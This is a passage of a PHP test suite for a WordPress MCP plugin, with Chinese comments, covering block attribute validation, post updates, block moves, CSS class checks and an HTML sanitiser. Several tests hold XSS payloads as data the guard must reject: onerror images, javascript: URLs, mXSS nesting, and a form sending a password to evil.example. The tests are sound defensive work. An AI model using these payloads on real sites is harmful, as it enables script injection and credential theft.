						$r3    = $b9_rpc( 905, 'post-create', [ 'title' => 'ysmcp03-b9-flow-ok2', 'content' => '<p>一般</p>' ] );
						$ok    = ! $r2['error'] && $made && false !== strpos( $r2['text'], '已核准寫入原始 HTML' ) && ! $r3['error'] && 0 === $r3['approval'];
						return $ok ? true : $b9_json( [ $r2, $made, $r3 ] );
					} finally {
						$b9_set_raw( 0 );
					}
				}
			);
		}
		YSRequestContext::clear();
		wp_set_current_user( $b9_admin );
	}

	// ═══════════════ 7. 只擋這次新增或修改的部分 ═══════════════
	$b9_legacy_attrs = [
		'kind'  => 'picks',
		'title' => '舊',
		'num'   => 'abc',
		'x'     => [
			'count'    => 3,
			'category' => 'news',
		],
	];
	$b9_legacy_blk   = $b9_mk( $b9_legacy_attrs );
	$b9_try(
		'[7] 前提：舊區塊不合規（num 型別錯、x.category 沒宣告的子鍵）',
		static function () use ( $b9_block, $b9_legacy_attrs, $b9_json ) {
			$r  = YSBlockTools::validate_attrs( $b9_block, $b9_legacy_attrs, array_keys( $b9_legacy_attrs ) );
			$e  = implode( ' ', $r['errors'] );
			return false !== strpos( $e, 'num' ) && false !== strpos( $e, 'category' ) ? true : $b9_json( $r );
		}
	);
	$b9_l1 = $b9_insert( 'ysmcp03-b9-legacy', $b9_p( '<p>舊段落</p>' ) . "\n\n" . $b9_legacy_blk );
	$b9_l1_attrs = static function () use ( $b9_l1, $b9_content, $b9_node ): array {
		$node = $b9_node( $b9_content( $b9_l1 ), '1' );
		return null === $node ? [] : (array) $node['attrs'];
	};
	$b9_try(
		'[7] block-update merge 只改 title：照改；沿用的舊鍵（num、x.category）不合規只警告，警告寫鍵名與清法（attrs_mode=replace、設 null）',
		static function () use ( $b9_l1, $b9_l1_attrs, $b9_hash, $b9_warn, $b9_json ) {
			$r = YSBlockTools::update( [ 'post_id' => $b9_l1, 'expected_hash' => $b9_hash( $b9_l1 ), 'path' => '1', 'attributes' => [ 'title' => '新標題' ] ] );
			$w = $b9_warn( $r );
			$a = $b9_l1_attrs();
			// 端點實測看到「…型別。。要清掉」：錯誤句尾的「。」接進警告句子時要拿掉。
			$ok = is_array( $r ) && false !== strpos( $w, '沿用的舊鍵不合規' ) && false !== strpos( $w, 'num' ) && false !== strpos( $w, 'category' ) && false !== strpos( $w, 'attrs_mode=replace' ) && false !== strpos( $w, 'null' ) && false === strpos( $w, '。。' )
				&& '新標題' === ( $a['title'] ?? '' ) && 'abc' === ( $a['num'] ?? '' ) && 'news' === ( $a['x']['category'] ?? '' );
			return $ok ? true : $b9_json( [ $r, $a ] );
		}
	);
	$b9_try(
		'[7] block-update merge 這次送的無效鍵照擋：沒宣告的頂層鍵、型別錯的 num、x 帶沒宣告的子鍵；內容沒動',
		static function () use ( $b9_l1, $b9_hash, $b9_content, $b9_err, $b9_json ) {
			$old = $b9_content( $b9_l1 );
			$a   = YSBlockTools::update( [ 'post_id' => $b9_l1, 'expected_hash' => $b9_hash( $b9_l1 ), 'path' => '1', 'attributes' => [ 'ysmcp03b9Bogus' => 1 ] ] );
			$b   = YSBlockTools::update( [ 'post_id' => $b9_l1, 'expected_hash' => $b9_hash( $b9_l1 ), 'path' => '1', 'attributes' => [ 'num' => 'xyz' ] ] );
			$c   = YSBlockTools::update( [ 'post_id' => $b9_l1, 'expected_hash' => $b9_hash( $b9_l1 ), 'path' => '1', 'attributes' => [ 'x' => [ 'count' => 3, 'price' => 1 ] ] ] );
			$ok  = $b9_err( $a, 'ys_mcp_block_attrs_invalid' ) && $b9_err( $b, 'ys_mcp_block_attrs_invalid' ) && $b9_err( $c, 'ys_mcp_block_attrs_invalid' ) && $old === $b9_content( $b9_l1 );
			return $ok ? true : $b9_json( [ $a, $b, $c ] );
		}
	);
	$b9_try(
		'[7] null 刪鍵：{"num": null} 刪頂層鍵；{"x.category": null} 刪子鍵（x 的 count 留著）；兩個都刪掉後不再有殘留鍵警告',
		static function () use ( $b9_l1, $b9_l1_attrs, $b9_hash, $b9_warn, $b9_json ) {
			$a  = YSBlockTools::update( [ 'post_id' => $b9_l1, 'expected_hash' => $b9_hash( $b9_l1 ), 'path' => '1', 'attributes' => [ 'num' => null ] ] );
			$x1 = $b9_l1_attrs();
			$b  = YSBlockTools::update( [ 'post_id' => $b9_l1, 'expected_hash' => $b9_hash( $b9_l1 ), 'path' => '1', 'attributes' => [ 'x.category' => null ] ] );
			$x2 = $b9_l1_attrs();
			$ok = is_array( $a ) && ! array_key_exists( 'num', $x1 ) && is_array( $b ) && [ 'count' => 3 ] === ( $x2['x'] ?? null ) && false === strpos( $b9_warn( $b ), '沿用的舊鍵不合規' );
			return $ok ? true : $b9_json( [ $a, $x1, $b, $x2 ] );
		}
	);
	$b9_try(
		'[7] 點路徑的限制：replace 不收點路徑、點路徑只收 null、merge 的物件裡有 null 而且原本還有沒送的子鍵時拒收（提示用點路徑）',
		static function () use ( $b9_l1, $b9_hash, $b9_err, $b9_msg, $b9_json ) {
			$base = [ 'post_id' => $b9_l1, 'expected_hash' => $b9_hash( $b9_l1 ), 'path' => '1' ];
			$a    = YSBlockTools::update( $base + [ 'attrs_mode' => 'replace', 'attributes' => [ 'kind' => 'picks', 'x.count' => null ] ] );
			$b    = YSBlockTools::update( $base + [ 'attributes' => [ 'x.count' => 5 ] ] );
			$c    = YSBlockTools::update( $base + [ 'attributes' => [ 'x' => [ 'layout' => null ] ] ] );
			$ok   = $b9_err( $a, 'ys_mcp_block_attrs_path' ) && $b9_err( $b, 'ys_mcp_block_attrs_path' ) && $b9_err( $c, 'ys_mcp_block_attrs_path' ) && false !== strpos( $b9_msg( $c ), 'x.子鍵' );
			return $ok ? true : $b9_json( [ $a, $b, $c ] );
		}
	);
	$b9_try(
		'[7] attrs_mode=replace：整份換掉，舊鍵（x）不見',
		static function () use ( $b9_l1, $b9_l1_attrs, $b9_hash, $b9_json ) {
			$r = YSBlockTools::update( [ 'post_id' => $b9_l1, 'expected_hash' => $b9_hash( $b9_l1 ), 'path' => '1', 'attrs_mode' => 'replace', 'attributes' => [ 'kind' => 'picks', 'title' => '整份' ] ] );
			$a = $b9_l1_attrs();
			return is_array( $r ) && [ 'kind' => 'picks', 'title' => '整份' ] === $a ? true : $b9_json( [ $r, $a ] );
		}
	);
	// post-update 逐塊比。
	$b9_l2_html = $b9_p( '<p>舊段落</p>' ) . "\n\n" . $b9_legacy_blk;
	$b9_l2      = $b9_insert( 'ysmcp03-b9-legacy2', $b9_l2_html );
	$b9_try(
		'[7] post-update：沒變的舊區塊不合規只警告（寫位置 1 與清法），新段落寫入',
		static function () use ( $b9_l2, $b9_l2_html, $b9_p, $b9_content, $b9_warn, $b9_json ) {
			$new = $b9_l2_html . "\n\n" . $b9_p( '<p>新段落</p>' );
			$r   = YSPostTools::update_post( [ 'post_id' => $b9_l2, 'content' => $new ] );
			$w   = $b9_warn( $r );
			$ok  = is_array( $r ) && false !== strpos( $w, '沒有變動的既有區塊不合規' ) && false !== strpos( $w, '1 wp:ysmcp03b9/sec' ) && false === strpos( $w, '。。' ) && $new === $b9_content( $b9_l2 );
			return $ok ? true : $b9_json( $r );
		}
	);
	$b9_try(
		'[7] post-update：只搬舊區塊的位置（序列化沒變）不算改動，照收',
		static function () use ( $b9_l2, $b9_legacy_blk, $b9_p, $b9_content, $b9_json ) {
			$new = $b9_legacy_blk . "\n\n" . $b9_p( '<p>舊段落</p>' ) . "\n\n" . $b9_p( '<p>新段落</p>' );
			$r   = YSPostTools::update_post( [ 'post_id' => $b9_l2, 'content' => $new ] );
			return is_array( $r ) && $new === $b9_content( $b9_l2 ) ? true : $b9_json( $r );
		}
	);
	$b9_try(
		'[7] post-update：改過的舊區塊（title 改了，num、x.category 還是錯）照擋 ys_mcp_block_attrs_invalid，訊息寫「只擋這次新增或改動的區塊」；內容沒動',
		static function () use ( $b9_l2, $b9_legacy_attrs, $b9_mk, $b9_p, $b9_content, $b9_err, $b9_msg, $b9_json ) {
			$old     = $b9_content( $b9_l2 );
			$changed = $b9_mk( array_merge( $b9_legacy_attrs, [ 'title' => '改過' ] ) );
			$r       = YSPostTools::update_post( [ 'post_id' => $b9_l2, 'content' => $changed . "\n\n" . $b9_p( '<p>舊段落</p>' ) ] );
			$ok      = $b9_err( $r, 'ys_mcp_block_attrs_invalid' ) && false !== strpos( $b9_msg( $r ), '只擋這次新增或改動的區塊' ) && $old === $b9_content( $b9_l2 );
			return $ok ? true : $b9_json( $r );
		}
	);
	// 安全檢查＋merge：舊區塊的屬性裡有 javascript: 網址。
	$b9_l3 = $b9_insert( 'ysmcp03-b9-sec-blk', $b9_mk( [ 'kind' => 'picks', 'title' => '舊', 'link' => 'javascript:alert(1)' ] ) );
	$b9_try(
		'[7] 安全＋merge：舊區塊的 link 是 javascript:，只改 title 照收、警告「既有內容含不安全 HTML」；這次送的 title 帶 onerror、改 link 成新的 javascript: 都拒收',
		static function () use ( $b9_l3, $b9_hash, $b9_content, $b9_warn, $b9_err, $b9_unsafe, $b9_json ) {
			$a   = YSBlockTools::update( [ 'post_id' => $b9_l3, 'expected_hash' => $b9_hash( $b9_l3 ), 'path' => '0', 'attributes' => [ 'title' => '新' ] ] );
			$mid = $b9_content( $b9_l3 );
			$b   = YSBlockTools::update( [ 'post_id' => $b9_l3, 'expected_hash' => $b9_hash( $b9_l3 ), 'path' => '0', 'attributes' => [ 'title' => '<img src=x onerror=alert(1)>' ] ] );
			$c   = YSBlockTools::update( [ 'post_id' => $b9_l3, 'expected_hash' => $b9_hash( $b9_l3 ), 'path' => '0', 'attributes' => [ 'link' => 'javascript:alert(2)' ] ] );
			$ok  = is_array( $a ) && false !== strpos( $b9_warn( $a ), '既有內容含不安全 HTML' ) && $b9_err( $b, $b9_unsafe ) && $b9_err( $c, $b9_unsafe ) && $mid === $b9_content( $b9_l3 );
			return $ok ? true : $b9_json( [ $a, $b, $c ] );
		}
	);
	// 安全檢查＋post-update：舊段落有 onclick（管理員放的追蹤碼）。
	$b9_l4_html = $b9_p( '<p onclick="track()">舊追蹤</p>' ) . "\n\n" . $b9_p( '<p>一般</p>' );
	$b9_l4      = $b9_insert( 'ysmcp03-b9-sec-post', $b9_l4_html );
	$b9_try(
		'[7] 安全＋post-update：舊段落的 onclick 沒動、加新段落照收，警告「既有內容含不安全 HTML」',
		static function () use ( $b9_l4, $b9_l4_html, $b9_p, $b9_content, $b9_warn, $b9_json ) {
			$new = $b9_l4_html . "\n\n" . $b9_p( '<p>新段落</p>' );
			$r   = YSPostTools::update_post( [ 'post_id' => $b9_l4, 'content' => $new ] );
			return is_array( $r ) && false !== strpos( $b9_warn( $r ), '既有內容含不安全 HTML' ) && $new === $b9_content( $b9_l4 ) ? true : $b9_json( $r );
		}
	);
	$b9_try(
		'[7] 安全＋post-update：新寫的 onclick（不同的值）、再複製一份一樣的 onclick（數量變多）都拒收 ys_mcp_unsafe_html；內容沒動',
		static function () use ( $b9_l4, $b9_p, $b9_content, $b9_err, $b9_unsafe, $b9_json ) {
			$old = $b9_content( $b9_l4 );
			$a   = YSPostTools::update_post( [ 'post_id' => $b9_l4, 'content' => $old . "\n\n" . $b9_p( '<p onclick="steal()">新</p>' ) ] );
			$b   = YSPostTools::update_post( [ 'post_id' => $b9_l4, 'content' => $old . "\n\n" . $b9_p( '<p onclick="track()">舊追蹤</p>' ) ] );
			return $b9_err( $a, $b9_unsafe ) && $b9_err( $b, $b9_unsafe ) && $old === $b9_content( $b9_l4 ) ? true : $b9_json( [ $a, $b ] );
		}
	);
	$b9_try(
		'[7] 安全＋post-update：舊段落改字、onclick 原封不動照收（只警告，這是刻意的取捨）；拿掉 onclick 照收、不再警告',
		static function () use ( $b9_l4, $b9_p, $b9_warn, $b9_json ) {
			$a = YSPostTools::update_post( [ 'post_id' => $b9_l4, 'content' => $b9_p( '<p onclick="track()">改過的字</p>' ) . "\n\n" . $b9_p( '<p>一般</p>' ) ] );
			$b = YSPostTools::update_post( [ 'post_id' => $b9_l4, 'content' => $b9_p( '<p>改過的字</p>' ) . "\n\n" . $b9_p( '<p>一般</p>' ) ] );
			$ok = is_array( $a ) && false !== strpos( $b9_warn( $a ), '既有內容含不安全 HTML' ) && is_array( $b ) && false === strpos( $b9_warn( $b ), '不安全' );
			return $ok ? true : $b9_json( [ $a, $b ] );
		}
	);

	// ═══════════════ 8. post-create／post-update 的 categories、tags ═══════════════
	$b9_try(
		'[8] page 沒有 category：categories: []、tags: []、[0]、[""] 當沒給（核准前權限檢查 can_create 與建立都過）',
		static function () use ( $b9_json ) {
			$input = [ 'post_type' => 'page', 'title' => 'ysmcp03-b9-page', 'categories' => [], 'tags' => [ '' ] ];
			$a     = YSPostTools::can_create( $input );
			$b     = YSPostTools::create_post( $input );
			$c     = YSPostTools::can_create( [ 'post_type' => 'page', 'title' => 'x', 'categories' => [ 0 ] ] );
			return true === $a && is_array( $b ) && (int) ( $b['post']['id'] ?? 0 ) > 0 && true === $c ? true : $b9_json( [ $a, $b, $c ] );
		}
	);
	$b9_try(
		'[8] page 給非空的 categories（[1] 或 ["News"]）：拒收 ys_mcp_taxonomy_not_supported，訊息寫「這個類型的分類法請用 terms-assign」與它有的分類法；沒建頁面',
		static function () use ( $b9_err, $b9_msg, $b9_count, $b9_json ) {
			$a  = YSPostTools::can_create( [ 'post_type' => 'page', 'title' => 'ysmcp03-b9-page-bad', 'categories' => [ 1 ] ] );
			$b  = YSPostTools::create_post( [ 'post_type' => 'page', 'title' => 'ysmcp03-b9-page-bad', 'categories' => [ 'News' ] ] );
			$ok = $b9_err( $a, 'ys_mcp_taxonomy_not_supported' ) && $b9_err( $b, 'ys_mcp_taxonomy_not_supported' ) && false !== strpos( $b9_msg( $a ), '這個類型的分類法請用 terms-assign' ) && false !== strpos( $b9_msg( $a ), '它有的分類法' ) && 0 === $b9_count( 'ysmcp03-b9-page-bad' );
			return $ok ? true : $b9_json( [ $a, $b ] );
		}
	);
	$b9_try(
		'[8] post 照舊：categories 給存在的分類 ID 照收',
		static function () use ( $b9_json ) {
			$cat = (int) get_option( 'default_category' );
			$r   = YSPostTools::can_create( [ 'post_type' => 'post', 'title' => 'x', 'categories' => [ $cat ] ] );
			return true === $r ? true : $b9_json( $r );
		}
	);

	// ═══════════════ 9. block-move 的 new_path ═══════════════
	$b9_mv = $b9_insert(
		'ysmcp03-b9-move',
		$b9_p( '<p>A</p>' ) . "\n\n" . $b9_p( '<p>B</p>' ) . "\n\n" . $b9_p( '<p>C</p>' ) . "\n\n"
			. '<!-- wp:group --><div class="wp-block-group">' . $b9_p( '<p>G1</p>' ) . '</div><!-- /wp:group -->'
	);
	$b9_move_cases = [
		[ '0 移到 index 3（移動前第 3 個＝group 之前）→ 2', [ 'path' => '0', 'index' => 3 ], '2' ],
		[ '2 移到 index 0 → 0', [ 'path' => '2', 'index' => 0 ], '0' ],
		[ '0 移到最後（index 4）→ 3', [ 'path' => '0', 'index' => 4 ], '3' ],
		[ '3 移進 group（parent_path 2、index 0）→ 2.0', [ 'path' => '3', 'parent_path' => '2', 'index' => 0 ], '2.0' ],
		[ '2.0 移回最外層 index 0 → 0', [ 'path' => '2.0', 'index' => 0 ], '0' ],
	];
	foreach ( $b9_move_cases as $b9_case ) {
		$b9_try(
			'[9] block-move：' . $b9_case[0] . '；new_path 那塊就是 A',
			static function () use ( $b9_mv, $b9_case, $b9_hash, $b9_content, $b9_block_at, $b9_json ) {
				$r = YSBlockTools::move( [ 'post_id' => $b9_mv, 'expected_hash' => $b9_hash( $b9_mv ) ] + $b9_case[1] );
				$p = is_array( $r ) ? (string) ( $r['new_path'] ?? '' ) : '';
				return $b9_case[2] === $p && false !== strpos( $b9_block_at( $b9_content( $b9_mv ), $p ), '<p>A</p>' ) && false !== strpos( (string) ( $r['message'] ?? '' ), $p ) ? true : $b9_json( [ $r, $b9_content( $b9_mv ) ] );
			}
		);
	}
	$b9_try(
		'[9] block-move 的工具說明：強調 index 以「移動前」的樹為準、回傳 new_path',
		static function () use ( $b9_json ) {
			$d = (string) ( YSBlockTools::definitions()['block-move']['description'] ?? '' );
			return false !== strpos( $d, '移動前' ) && false !== strpos( $d, 'new_path' ) ? true : $b9_json( $d );
		}
	);

	// ═══════════════ 10. 模組前台類別撞名 ═══════════════
	$b9_try(
		'[10] css_selector_classes：只看選擇器（註解、url()、選擇器裡的字串、宣告不算；@media 裡的算）',
		static function () use ( $b9_json ) {
			$r = YSModuleRegistrations::css_selector_classes( '.a{} .b .c:hover{} @media(x){.d{}} /* .e{} */ a[href$=".f"]{} .g{background:url(.h.png)}' );
			return [ 'a', 'b', 'c', 'd', 'g' ] === $r ? true : $b9_json( $r );
		}
	);
	$b9_try(
		'[10] front_css_classes：暫時模組前台 CSS 的類別都在（掛模組名稱），註解、字串、url() 裡的不在',
		static function () use ( $b9_name, $b9_json ) {
			$r    = YSModuleRegistrations::front_css_classes();
			$want = [ 'ysmcp03-b9-card', 'ysmcp03b9r-hero', 'ysmcp03-b9-title', 'ysmcp03-b9-mq', 'ysmcp03-b9-bg' ];
			$ok   = true;
			foreach ( $want as $name ) {
				$ok = $ok && $b9_name === ( $r[ $name ] ?? null );
			}
			foreach ( [ 'ysmcp03-b9-comment', 'ysmcp03-b9-attr', 'ysmcp03-b9-url' ] as $name ) {
				$ok = $ok && ! isset( $r[ $name ] );
			}
			return $ok ? true : $b9_json( array_filter( $r, static fn( $k ) => false !== strpos( (string) $k, 'ysmcp03' ), ARRAY_FILTER_USE_KEY ) );
		}
	);
	$b9_try(
		'[10] 有快取：快取表有 module_front_css 列；改了 .css、清掉請求內的記憶後還是舊結果（不會每次請求都掃）',
		static function () use ( $b9_dir, $b9_put, $b9_front_css, $b9_reload, $b9_json ) {
			global $wpdb;
			$table = YSCacheStore::table();
			$rows  = (int) $wpdb->get_var( $wpdb->prepare( "SELECT COUNT(*) FROM {$table} WHERE cache_key LIKE %s", $wpdb->esc_like( YSModuleRegistrations::FRONT_CSS_CACHE . 'ysmcp03-b9-css:' ) . '%' ) ); // phpcs:ignore WordPress.DB
			$b9_put( $b9_dir . '/assets/css/front.css', $b9_front_css . ".ysmcp03-b9-new{margin:0}\n" );
			$b9_reload();
			$r = YSModuleRegistrations::front_css_classes();
			return 1 === $rows && isset( $r['ysmcp03-b9-card'] ) && ! isset( $r['ysmcp03-b9-new'] ) ? true : $b9_json( [ $rows, isset( $r['ysmcp03-b9-new'] ) ] );
		}
	);
	$b9_try(
		'[10] check_local_class：local 類別名是模組前台類別只警告 local_name_in_module_css（寫模組名、另取名的建議），沒有錯誤；別的名稱沒有這個警告',
		static function () use ( $b9_name, $b9_json ) {
			$ctx = [
				'global_names'      => [],
				'module_names'      => [],
				'reserved_prefixes' => [],
				'front_classes'     => YSGsEnvironment::module_front_classes(),
				'palette'           => [],
			];
			$a   = YSGsWriteTools::check_local_class( [ 'name' => 'ysmcp03-b9-card', 'css' => '.ysmcp03-b9-card{margin:0}' ], $ctx, 'local_css[0]' );
			$b   = YSGsWriteTools::check_local_class( [ 'name' => 'pg-ysmcp03-b9-card', 'css' => '.pg-ysmcp03-b9-card{margin:0}' ], $ctx, 'local_css[1]' );
			$hit = array_values( array_filter( $a['warnings'], static fn( $w ) => 'local_name_in_module_css' === ( $w['code'] ?? '' ) ) );
			$ok  = [] === $a['errors'] && 1 === count( $hit ) && false !== strpos( (string) $hit[0]['message'], $b9_name ) && false !== strpos( (string) $hit[0]['message'], '這是模組' ) && false !== strpos( (string) $hit[0]['message'], 'pg-ysmcp03-b9-card' )
				&& [] === array_filter( $b['warnings'], static fn( $w ) => 'local_name_in_module_css' === ( $w['code'] ?? '' ) );
			return $ok ? true : $b9_json( [ $a, $b ] );
		}
	);
	if ( $b9_gs_on ) {
		$b9_try(
			'[10] greenshift-markup-validate：local_css 用模組前台類別名時回警告 local_name_in_module_css',
			static function () use ( $b9_gs_el, $b9_json ) {
				$r = YSGsReadTools::markup_validate( [ 'markup' => $b9_gs_el(), 'local_css' => [ [ 'name' => 'ysmcp03-b9-card', 'css' => '.ysmcp03-b9-card{margin:0}' ] ] ] );
				return false !== strpos( $b9_json( $r ), 'local_name_in_module_css' ) ? true : $b9_json( $r );
			}
		);
	} else {
		$b9_skipped( '[10] greenshift-markup-validate', 'GreenShift 沒載入' );
	}

	// ═══════════════ 12. 獨立審查找到的繞法（紅的那輪跑在審查前的版本）═══════════════
	$b9_doc = static function ( string $new, string $old ) {
		return YSHtmlGuard::check_document( $new, $old, 'content' );
	};
	$b9_try(
		'[12] mXSS：svg 裡疊兩層 ‹style›（‹svg›‹style›‹style›‹img onerror›）拒收；svg 的 ‹style›‹![CDATA[…]]› 照收',
		static function () use ( $b9_doc, $b9_err, $b9_unsafe, $b9_json ) {
			$a = YSBlockTools::check_content( '<svg><style><style><img src=x onerror=alert(1)></style></svg>', [ 'field' => 'content' ] );
			$b = $b9_doc( '<svg viewBox="0 0 10 10"><style><![CDATA[.a{fill:red}]]></style><path class="a" d="M0 0h10v10z"/></svg>', '' );
			return $b9_err( $a, $b9_unsafe ) && [] === $b ? true : $b9_json( [ $a, $b ] );
		}
	);
	$b9_try(
		'[12] 容器標籤的內容算進比對：舊的 ‹noscript›、‹iframe›、‹object› 裡換了內容拒收；完全沒變只警告',
		static function () use ( $b9_doc, $b9_json ) {
			$pairs = [
				[ '<noscript><p>舊</p></noscript>', '<noscript><p title="</noscript><img src=x onerror=alert(1)>">舊</p></noscript>' ],
				[ '<iframe src="https://example.com/"></iframe>', '<iframe src="https://example.com/"><img src=x onerror=alert(1)></iframe>' ],
				[ '<object data="https://example.com/a.swf"></object>', '<object data="https://example.com/a.swf"><param name="allowScriptAccess" value="always"></object>' ],
			];
			$out = [];
			$ok  = true;
			foreach ( $pairs as $pair ) {
				$changed = $b9_doc( $pair[1], $pair[0] );
				$same    = $b9_doc( $pair[0], $pair[0] );
				$out[]   = [ $changed, $same ];
				$ok      = $ok && is_wp_error( $changed ) && is_array( $same ) && false !== strpos( implode( ' ', $same ), '既有內容含不安全 HTML' );
			}
			return $ok ? true : $b9_json( $out );
		}
	);
	$b9_try(
		'[12] 送到外站的 ‹form›：action 前面有控制字元（&#1;https://外站）拒收',
		static function () use ( $b9_doc, $b9_json ) {
			$r = $b9_doc( '<form action="&#1;https://evil.example/x"><input name="pw"></form>', '' );
			return is_wp_error( $r ) ? true : $b9_json( $r );
		}
	);
	$b9_try(
		'[12] 屬性 JSON 逃出引號、後面留下沒關好的屬性（{"url":"x\" onmouseover=alert(1) y="}）拒收',
		static function () use ( $b9_err, $b9_unsafe, $b9_json ) {
			$r = YSBlockTools::check_content( '<!-- wp:ysmcp03b9/none {"url":"x' . '\\' . '" onmouseover=alert(1) y="} /-->', [ 'field' => 'content' ] );
			return $b9_err( $r, $b9_unsafe ) ? true : $b9_json( $r );
		}
	);
	$b9_try(
		'[12] 發現超過 300 處：舊內容 300 個 onclick、再加一個新的拒收；內容完全沒變只警告',
		static function () use ( $b9_doc, $b9_json ) {
			$old = str_repeat( '<p onclick="track()">x</p>', 300 );
			$a   = $b9_doc( $old . '<p onclick="steal()">x</p>', $old );
			$b   = $b9_doc( $old, $old );
			return is_wp_error( $a ) && is_array( $b ) ? true : $b9_json( [ is_wp_error( $a ) ? $a->get_error_message() : count( (array) $a ), is_wp_error( $b ) ? $b->get_error_message() : 'ok' ] );
		}
	);
	$b9_try(
		'[12] 太深的值：30 層深處的 javascript: 拒收（check_value 與區塊屬性 JSON）',
		static function () use ( $b9_err, $b9_unsafe, $b9_json ) {
			$deep = 'javascript:alert(1)';
			for ( $i = 0; $i < 30; $i++ ) {
				$deep = [ 'a' => $deep ];
			}
			$a = YSHtmlGuard::check_value( $deep, null, 'value' );
			$b = YSBlockTools::check_content( '<!-- wp:ysmcp03b9/none ' . wp_json_encode( [ 'x' => $deep ] ) . ' /-->', [ 'field' => 'content' ] );
			// 1.4.0：太深的值會先被短代碼檢查以「太深」拒收（ys_mcp_data_shortcode），兩種錯誤碼都算拒收。
			$sc = \YangSheep\MCP\Security\YSShortcodeGuard::CODE;
			return ( $b9_err( $a, $b9_unsafe ) || $b9_err( $a, $sc ) ) && ( $b9_err( $b, $b9_unsafe ) || $b9_err( $b, $sc ) ) ? true : $b9_json( [ $a, $b ] );
		}
	);
	$b9_try(
		'[12] rest-request：小工具格式的 form_data（網址編碼）、instance.encoded（base64 序列化）裡的 ‹script›、onerror 拒收；decoded_params 解得開（1.1.0 起 /wp/v2/widgets 整條寫入封鎖，解碼改在 /wp/v2/widget-types/{id}/encode 驗）',
		static function () use ( $b9_err, $b9_unsafe, $b9_json ) {
			$enc = base64_encode( serialize( [ 'text' => '<img src=x onerror=alert(1)>' ] ) ); // phpcs:ignore WordPress.PHP.DiscouragedPHPFunctions
			$a   = YSRestTools::validate( [ 'method' => 'POST', 'path' => '/wp/v2/widget-types/text/encode', 'params' => [ 'form_data' => 'widget-text[2][text]=' . rawurlencode( '<script>alert(1)</script>' ) ] ] );
			$b   = YSRestTools::validate( [ 'method' => 'POST', 'path' => '/wp/v2/widget-types/text/encode', 'params' => [ 'instance' => [ 'encoded' => $enc, 'hash' => wp_hash( serialize( [ 'text' => '<img src=x onerror=alert(1)>' ] ) ) ] ] ] ); // phpcs:ignore WordPress.PHP.DiscouragedPHPFunctions
			$c   = YSRestTools::decoded_params( [ 'requests' => [ [ 'body' => [ 'form_data' => 'a[b]=%3Ci%3E' ] ] ] ] );
			$w   = YSRestTools::validate( [ 'method' => 'POST', 'path' => '/wp/v2/widgets', 'params' => [ 'id_base' => 'text', 'sidebar' => 'wp_inactive_widgets', 'form_data' => 'widget-text[2][text]=' . rawurlencode( '<script>alert(1)</script>' ) ] ] );
			$ok  = $b9_err( $a, $b9_unsafe ) && $b9_err( $b, $b9_unsafe ) && '<i>' === ( $c['requests.0.body.form_data']['a']['b'] ?? null ) && $b9_err( $w, 'ys_mcp_rest_blocked' );
			return $ok ? true : $b9_json( [ $a, $b, $c, $w ] );
		}
	);
	$b9_try(
		'[12] JSON 裡的網址：Interactivity API 的 data-wp-context 帶 javascript:、設定值是 JSON 字串帶 javascript: 都拒收；一般的 data-wp-context 新寫的也不收（1.4.0 補審 B，ys_mcp_data_shortcode），原本就有、沒改的照收並警告',
		static function () use ( $b9_doc, $b9_unsafe, $b9_json ) {
			$a   = $b9_doc( '<div data-wp-interactive="ysmcp03" data-wp-context=' . "'" . '{"url":"javascript:alert(1)"}' . "'" . '><a data-wp-bind--href="context.url">x</a></div>', '' );
			$b   = YSHtmlGuard::check_value( [ 'cfg' => '{"link":"javascript:alert(1)"}' ], null, 'value' );
			$ctx = '<div data-wp-interactive="ysmcp03" data-wp-context=' . "'" . '{"open":false,"url":"https://example.com/"}' . "'" . '>x</div>';
			$c   = $b9_doc( $ctx, '' );
			$d   = $b9_doc( $ctx, $ctx );
			$ok  = is_wp_error( $a ) && is_wp_error( $b ) && $b9_unsafe === $b->get_error_code()
				&& is_wp_error( $c ) && \YangSheep\MCP\Security\YSShortcodeGuard::CODE === $c->get_error_code() && is_array( $d ) && [] !== $d;
			return $ok ? true : $b9_json( [ $a, $b, $c, $d ] );
		}
	);
	$b9_try(
		'[12] 舊的發現不能拿來偽裝：舊 onclick 換了同元素的 data-*、外站表單換了欄位、屬性 JSON 的舊值搬到別的屬性、沒關好的標籤前面多塞屬性，都拒收',
		static function () use ( $b9_doc, $b9_json ) {
			$pairs = [
				'onclick 換 data-u'   => [ '<p onclick="go(this.dataset.u)" data-u="/a">x</p>', '<p onclick="go(this.dataset.u)" data-u="https://evil.example/">x</p>' ],
				'外站表單換欄位'           => [ '<form action="https://newsletter.example/sub"><input name="email"></form>', '<form action="https://newsletter.example/sub"><input type="password" name="pw"></form>' ],
				'JSON 舊值搬到 url'     => [ '<!-- wp:ysmcp03b9/none {"note":"javascript:track()"} /-->', '<!-- wp:ysmcp03b9/none {"url":"javascript:track()"} /-->' ],
				'沒關好的標籤前面多塞 onclick' => [ '<p>x</p><p title="a <x', '<p>x</p><p title="a" onclick="evil()" data-x="<x' ],
			];
			$out = [];
			foreach ( $pairs as $label => $pair ) {
				$r = $b9_doc( $pair[1], $pair[0] );
				if ( ! is_wp_error( $r ) ) {
					$out[ $label ] = $r;
				}
			}
			return [] === $out ? true : $b9_json( $out );
		}
	);
	if ( $b9_gs_on ) {
		$b9_try(
			'[12] GreenShift 沒有路徑的錯誤：舊內容有 1 個私用區字元，新內容變 2 個拒收 ys_mcp_greenshift_rules；沒變只警告、警告沒有「。。」',
			static function () use ( $b9_p, $b9_err, $b9_json ) {
				$attrs = [ 'id' => 'gsbp-b9a0002', 'localId' => 'gsbp-b9a0002', 'tag' => 'div', 'type' => 'inner' ];
				$old   = '<!-- wp:greenshift-blocks/element ' . serialize_block_attributes( $attrs ) . " --><div>\u{E000}</div><!-- /wp:greenshift-blocks/element -->";
				$new   = $old . "\n\n" . $b9_p( "<p>\u{E000}新</p>" );
				$r     = YSBlockTools::check_content( $new, [ 'field' => 'content', 'update' => true, 'old' => $old ] );
				$s     = YSBlockTools::check_content( $old, [ 'field' => 'content', 'update' => true, 'old' => $old ] );
				$w     = is_array( $s ) ? implode( "\n", (array) ( $s['warnings'] ?? [] ) ) : '';
				return $b9_err( $r, 'ys_mcp_greenshift_rules' ) && false !== strpos( $w, '私用區字元' ) && false === strpos( $w, '。。' ) ? true : $b9_json( [ $r, $s ] );
			}
		);
	} else {
		$b9_skipped( '[12] GreenShift 沒有路徑的錯誤', 'GreenShift 沒載入' );
	}
	$b9_try(
		'[12] 核准綁定：執行時只放行核准單記的發現（鍵不在核准單裡拒收）；raw_html_keys 讀得回',
		static function () use ( $b9_set_raw, $b9_juchen, $b9_unsafe, $b9_json ) {
			$b9_set_raw( 1 );
			$out = [];
			try {
